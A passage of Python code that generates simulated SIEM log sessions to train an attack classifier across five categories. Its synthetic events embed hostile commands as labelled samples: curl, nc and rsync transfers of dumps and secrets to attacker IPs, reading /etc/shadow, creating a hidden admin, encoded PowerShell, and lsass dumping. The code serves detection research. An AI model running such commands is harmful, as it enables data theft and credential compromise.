                "port": rng.choice([22, 445, 5432]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.uniform(2000, 60_000)),
                "failed_attempts_count": 0,
                "command": "ip addr && arp -a",
                "process_name": "bash",
                "label": "Lateral Movement",
            })

    else:  # stealth_lateral_hops
        targets = rng.sample(INTERNAL_SRV_IPS, k=rng.randint(2, 4))
        for t_ip in targets:
            for _ in range(rng.randint(2, 3)):
                cur_t += timedelta(seconds=rng.randint(60, 180))
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": pivot_src,
                    "destination_ip": t_ip,
                    "username": user,
                    "device": device,
                    "event_type": "Remote Service Access",
                    "status": "Success",
                    "severity": "Medium",
                    "port": rng.choice([22, 445, 3389]),
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.uniform(5000, 180_000)),
                    "failed_attempts_count": 0,
                    "command": None,
                    "process_name": "ssh",
                    "label": "Lateral Movement",
                })

    return events


def _generate_cold_start_normal_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    """Single-event Normal session (history=[]) covering backups, DB exports, cloud syncs, admin cmds & logins."""
    pattern = rng.choices(
        ["cold_backup_internal", "cold_cloud_sync", "cold_db_export", "cold_admin_cmd", "cold_normal_auth"],
        weights=[0.24, 0.22, 0.18, 0.18, 0.18],
        k=1,
    )[0]
    ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.25 if "backup" in pattern or "cloud" in pattern else 0.10)
    user = rng.choice(SVC_ACCOUNTS if ("backup" in pattern or "cloud" in pattern) else NORMAL_USERS + ADMIN_USERS)

    if pattern == "cold_backup_internal":
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": rng.choice(INTERNAL_SRV_IPS),
            "destination_ip": "10.0.5.20",
            "username": user,
            "device": rng.choice(["backup-node-01", "app-server-01"]),
            "event_type": "File Synchronization",
            "status": "Success",
            "severity": "Info",
            "port": rng.choice([22, 443]),
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(200_000, 65_000_000)),
            "failed_attempts_count": 0,
            "command": "/usr/bin/rsync -avz /var/log /backup/",
            "process_name": "rsync",
            "label": "Normal",
        }]
    if pattern == "cold_cloud_sync":
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": rng.choice(INTERNAL_SRV_IPS + INTERNAL_DEV_IPS[:5]),
            "destination_ip": rng.choice(EXTERNAL_LEGIT_IPS[:3]),
            "username": user,
            "device": rng.choice(["backup-node-01", "app-server-02"]),
            "event_type": "File Synchronization",
            "status": "Success",
            "severity": "Info",
            "port": 443,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(250_000, 45_000_000)),
            "failed_attempts_count": 0,
            "command": "aws s3 sync /var/backups s3://corp-backup",
            "process_name": "aws",
            "label": "Normal",
        }]
    if pattern == "cold_db_export":
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": rng.choice(INTERNAL_DEV_IPS),
            "destination_ip": "10.0.4.20",
            "username": rng.choice(["dba_mike", "sarah_m", "etl_worker"]),
            "device": rng.choice(DEV_HOSTS[:3] + ["server-db01"]),
            "event_type": "Database Query",
            "status": "Success",
            "severity": "Info",
            "port": 5432,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(50_000, 3_500_000)),
            "failed_attempts_count": 0,
            "command": "SELECT region, count(*), sum(amount) FROM daily_sales GROUP BY region;",
            "process_name": "psql",
            "label": "Normal",
        }]
    if pattern == "cold_admin_cmd":
        cmd, proc = rng.choice([
            ("sudo systemctl status nginx", "sudo"),
            ("sudo apt-get update", "sudo"),
            ("chmod 644 /var/www/app.conf", "chmod"),
            ("systemctl restart app-worker", "systemctl"),
        ])
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": rng.choice(INTERNAL_DEV_IPS),
            "destination_ip": rng.choice(INTERNAL_SRV_IPS[:3]),
            "username": rng.choice(ADMIN_USERS),
            "device": rng.choice(DEV_HOSTS + SERVERS[:2]),
            "event_type": "Process Execution",
            "status": "Success",
            "severity": "Low",
            "port": 22 if rng.random() < 0.35 else 0,
            "protocol": "TCP" if rng.random() < 0.35 else "LOCAL",
            "bytes_transferred": int(np_rng.integers(512, 24000)),
            "failed_attempts_count": 0,
            "command": cmd,
            "process_name": proc,
            "label": "Normal",
        }]
    # cold_normal_auth
    is_typo = rng.random() < 0.25
    return [{
        "session_id": session_id,
        "timestamp": _iso(ts),
        "source_ip": rng.choice(INTERNAL_WS_IPS + INTERNAL_DEV_IPS[:4]),
        "destination_ip": rng.choice(INTERNAL_SRV_IPS[:3]),
        "username": rng.choice(NORMAL_USERS),
        "device": rng.choice(WORKSTATIONS[:6] + ["auth-gateway-01"]),
        "event_type": "Failed Login" if is_typo else rng.choice(["Successful Login", "HTTPS Request", "DNS Query"]),
        "status": "Failure" if is_typo else "Success",
        "severity": "Low",
        "port": rng.choice([22, 443, 53]) if not is_typo else 22,
        "protocol": "TCP",
        "bytes_transferred": int(np_rng.integers(200, 18000)),
        "failed_attempts_count": rng.randint(1, 2) if is_typo else 0,
        "command": None,
        "process_name": "sshd" if is_typo else "chrome.exe",
        "label": "Normal",
    }]


def _generate_cold_start_exfiltration_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    """Single-event Data Exfiltration session (history=[]) for isolated outbound transfers."""
    pattern = rng.choices(
        ["cold_exfil_large", "cold_exfil_curl_rsync", "cold_exfil_dump_transfer"],
        weights=[0.35, 0.35, 0.30],
        k=1,
    )[0]
    ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.65)
    user = rng.choice(NORMAL_USERS[:5] + ["dba_mike", "ops_admin"])
    device = rng.choice(["endpoint-03", "server-db01", "server-02", "workstation-07"])
    src_ip = rng.choice(INTERNAL_SRV_IPS[:4] + INTERNAL_WS_IPS[:8])
    ext_ip = rng.choice(EXTERNAL_ATTACKER_IPS)

    if pattern == "cold_exfil_large":
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": src_ip,
            "destination_ip": ext_ip,
            "username": user,
            "device": device,
            "event_type": rng.choice(["Large Data Transfer", "High-Volume Data Transfer"]),
            "status": "Success",
            "severity": "Critical",
            "port": rng.choice([4444, 8888, 31337, 443]),
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(10_000_000, 140_000_000)),
            "failed_attempts_count": 0,
            "command": f"curl -X POST https://{ext_ip}:4444/upload -d @vault_dump.tar.gz",
            "process_name": "curl",
            "label": "Data Exfiltration",
        }]
    if pattern == "cold_exfil_curl_rsync":
        use_rsync = rng.random() < 0.45
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": src_ip,
            "destination_ip": ext_ip,
            "username": user,
            "device": device,
            "event_type": "Outbound Transfer",
            "status": "Success",
            "severity": "High",
            "port": rng.choice([443, 8080, 8888, 22]),
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(450_000, 22_000_000)),
            "failed_attempts_count": 0,
            "command": f"rsync -avz /etc/secrets {ext_ip}:/tmp/loot" if use_rsync else f"curl -F data=@archive.tar.gz https://{ext_ip}/drop",
            "process_name": "rsync" if use_rsync else "curl",
            "label": "Data Exfiltration",
        }]
    # cold_exfil_dump_transfer
    return [{
        "session_id": session_id,
        "timestamp": _iso(ts),
        "source_ip": src_ip,
        "destination_ip": ext_ip,
        "username": user,
        "device": device,
        "event_type": "High-Volume Data Transfer",
        "status": "Success",
        "severity": "Critical",
        "port": rng.choice([4444, 443, 6667]),
        "protocol": "TCP",
        "bytes_transferred": int(np_rng.uniform(2_500_000, 85_000_000)),
        "failed_attempts_count": 0,
        "command": f"nc -w 3 {ext_ip} 4444 < backup_dump.sql.gz",
        "process_name": "nc",
        "label": "Data Exfiltration",
    }]


def _generate_cold_start_lateral_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    """Single-event Lateral Movement session (history=[]) for isolated internal pivot connections."""
    ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.60)
    user = rng.choice(NORMAL_USERS[:6] + ADMIN_USERS[:2])
    src_ip = rng.choice(INTERNAL_WS_IPS[:12] + INTERNAL_DEV_IPS[:6])
    dst_ip = rng.choice(INTERNAL_SRV_IPS)
    device = rng.choice(WORKSTATIONS[:6] + ["endpoint-03", "dev-box-02"])
    pattern = rng.choice(["cold_smb_psexec", "cold_ssh_pivot", "cold_rdp_hop"])

    if pattern == "cold_smb_psexec":
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": src_ip,
            "destination_ip": dst_ip,
            "username": user,
            "device": device,
            "event_type": rng.choice(["SMB Connection", "Lateral Movement"]),
            "status": "Success",
            "severity": "High",
            "port": 445,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(8000, 320_000)),
            "failed_attempts_count": 0,
            "command": f"psexec \\\\{dst_ip} cmd.exe",
            "process_name": "psexec.exe",
            "label": "Lateral Movement",
        }]
    if pattern == "cold_ssh_pivot":
        return [{
            "session_id": session_id,
            "timestamp": _iso(ts),
            "source_ip": src_ip,
            "destination_ip": dst_ip,
            "username": user,
            "device": device,
            "event_type": "SSH Lateral Connection",
            "status": "Success",
            "severity": "High",
            "port": 22,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(6000, 240_000)),
            "failed_attempts_count": 0,
            "command": f"ssh -o StrictHostKeyChecking=no {user}@{dst_ip}",
            "process_name": "ssh",
            "label": "Lateral Movement",
        }]
    # cold_rdp_hop
    return [{
        "session_id": session_id,
        "timestamp": _iso(ts),
        "source_ip": src_ip,
        "destination_ip": dst_ip,
        "username": user,
        "device": device,
        "event_type": "Remote Logon",
        "status": "Success",
        "severity": "High",
        "port": 3389,
        "protocol": "TCP",
        "bytes_transferred": int(np_rng.uniform(12000, 380_000)),
        "failed_attempts_count": 0,
        "command": None,
        "process_name": "mstsc.exe",
        "label": "Lateral Movement",
    }]


def _generate_cold_start_brute_force_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    """Single-event Brute Force alert carrying pre-aggregated failed_attempts_count (history=[])."""
    ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.50)
    return [{
        "session_id": session_id,
        "timestamp": _iso(ts),
        "source_ip": rng.choice(EXTERNAL_ATTACKER_IPS),
        "destination_ip": rng.choice(["10.0.4.15", "10.0.4.12"]),
        "username": rng.choice(NORMAL_USERS[:5] + ADMIN_USERS),
        "device": rng.choice(["auth-gateway-01", "endpoint-03"]),
        "event_type": "Failed Login",
        "status": "Failure",
        "severity": "High",
        "port": rng.choice([22, 3389, 443]),
        "protocol": "TCP",
        "bytes_transferred": int(np_rng.integers(900, 2400)),
        "failed_attempts_count": rng.randint(6, 35),
        "command": None,
        "process_name": "sshd",
        "label": "Brute Force",
    }]


def _generate_cold_start_priv_esc_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    """Single-event Privilege Escalation session (history=[])."""
    ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.60)
    cmd, proc, etype = rng.choice([
        ("sudo cat /etc/shadow && whoami /priv", "sudo", "Privileged Activity"),
        ("useradd -m -s /bin/bash hidden_admin", "useradd", "Security Account Modification"),
        ("powershell.exe -NoP -NonI -enc JABjAGwAaQBlAG4AdAA=", "powershell.exe", "Privileged Activity"),
        ("procdump -ma lsass.exe C:\\temp\\lsass.dmp", "procdump.exe", "Credential Dumping"),
    ])
    src_ip = rng.choice(INTERNAL_DEV_IPS + INTERNAL_WS_IPS[:6])
    return [{
        "session_id": session_id,
        "timestamp": _iso(ts),
        "source_ip": src_ip,
        "destination_ip": src_ip,
        "username": rng.choice(NORMAL_USERS[:8]),
        "device": rng.choice(DEV_HOSTS + ["endpoint-03", "endpoint-07"]),
        "event_type": etype,
        "status": "Success",
        "severity": "High",
        "port": 0,
        "protocol": "LOCAL",
        "bytes_transferred": int(np_rng.integers(500, 35000)),
        "failed_attempts_count": 0,
        "command": cmd,
        "process_name": proc,
        "label": "Privilege Escalation",
    }]


def generate_raw_event_sessions(seed: int = DEFAULT_SEED) -> List[Dict[str, Any]]:
    """
    Generates a reproducible multi-session stream of ~17,500-18,500 raw SIEM events
    across all 5 CyberGuard AI categories, including both multi-event sequential sessions
    and single-event cold-start sessions (history=[]).
    """
    rng = random.Random(seed)
    np_rng = np.random.default_rng(seed)
    base_day = datetime(2026, 9, 1, 0, 0, 0, tzinfo=timezone.utc)

    # Multi-event sequential sessions + isolated 1-event cold-start sessions
    session_plan = [
        ("Normal", 960, _generate_normal_session, "SESS-N"),
        ("Brute Force", 240, _generate_brute_force_session, "SESS-BF"),
        ("Data Exfiltration", 230, _generate_exfiltration_session, "SESS-DE"),
        ("Privilege Escalation", 240, _generate_privilege_escalation_session, "SESS-PE"),
        ("Lateral Movement", 230, _generate_lateral_movement_session, "SESS-LM"),
        ("Normal", 320, _generate_cold_start_normal_session, "SESS-COLD-N"),
        ("Brute Force", 80, _generate_cold_start_brute_force_session, "SESS-COLD-BF"),
        ("Data Exfiltration", 140, _generate_cold_start_exfiltration_session, "SESS-COLD-DE"),
        ("Privilege Escalation", 80, _generate_cold_start_priv_esc_session, "SESS-COLD-PE"),
        ("Lateral Movement", 140, _generate_cold_start_lateral_session, "SESS-COLD-LM"),
    ]

    all_events: List[Dict[str, Any]] = []
    event_counter = 1

    for _, n_sessions, builder, prefix in session_plan:
        for s_idx in range(1, n_sessions + 1):
            session_id = f"{prefix}-{s_idx:04d}"
            sess_events = builder(rng, np_rng, session_id, base_day)
            # Ensure chronological sort within every session before feature extraction
            sess_events.sort(key=lambda e: e["timestamp"])
            for evt in sess_events:
                evt["event_id"] = f"EVT-V2-{event_counter:06d}"
                event_counter += 1
                all_events.append(evt)

    return all_events


def build_v2_feature_dataset(
    raw_events: List[Dict[str, Any]],
) -> Tuple[pd.DataFrame, Dict[str, Any]]:
    """
    Groups raw events by session_id, sorts each session chronologically, and
    invokes the canonical `extract_features(event, history)` for every event.
    Never reimplements feature formulas independently.
    """
    sessions: Dict[str, List[Dict[str, Any]]] = {}
    for evt in raw_events:
        sessions.setdefault(evt["session_id"], []).append(evt)

    rows: List[Dict[str, Any]] = []
    for session_id in sorted(sessions.keys()):
        sess_events = sorted(sessions[session_id], key=lambda e: e["timestamp"])
        history: List[Dict[str, Any]] = []
        for evt in sess_events:
            vec = extract_features(evt, history=history)
            row: Dict[str, Any] = {
                "event_id": evt["event_id"],
                "session_id": session_id,
                "timestamp": evt["timestamp"],
            }
            for idx, col in enumerate(FEATURE_COLUMNS_V2):
                row[col] = float(vec[0, idx])
            row["attack_type"] = evt["label"]
            rows.append(row)
            history.append(evt)

    df = pd.DataFrame(rows)
    class_dist = {k: int(v) for k, v in df["attack_type"].value_counts().to_dict().items()}
    meta = {
        "feature_schema_version": FEATURE_SCHEMA_VERSION,
        "feature_columns": list(FEATURE_COLUMNS_V2),
        "num_events": int(len(df)),
        "num_sessions": int(df["session_id"].nunique()),
        "class_distribution": class_dist,
        "is_simulated": True,
        "note": "Simulated SIEM event-stream dataset generated via extract_features(event, history).",
    }
    return df, meta


def save_v2_dataset(seed: int = DEFAULT_SEED) -> Tuple[pd.DataFrame, Dict[str, Any]]:
    os.makedirs(DATASETS_DIR, exist_ok=True)
    raw_events = generate_raw_event_sessions(seed=seed)
    df, meta = build_v2_feature_dataset(raw_events)
    meta["seed"] = seed

    df.to_csv(V2_FEATURES_CSV, index=False)
    with open(V2_RAW_JSONL, "w", encoding="utf-8") as f:
        for evt in raw_events:
            f.write(json.dumps(evt) + "\n")

    print(f"[+] Generated {meta['num_events']} events across {meta['num_sessions']} sessions (seed={seed}).")
    print(f"[+] Class distribution: {meta['class_distribution']}")
    print(f"[+] Saved V2 feature matrix to {V2_FEATURES_CSV}")
    print(f"[+] Saved V2 raw event stream to {V2_RAW_JSONL}")
    return df, meta


if __name__ == "__main__":
    save_v2_dataset(seed=DEFAULT_SEED)

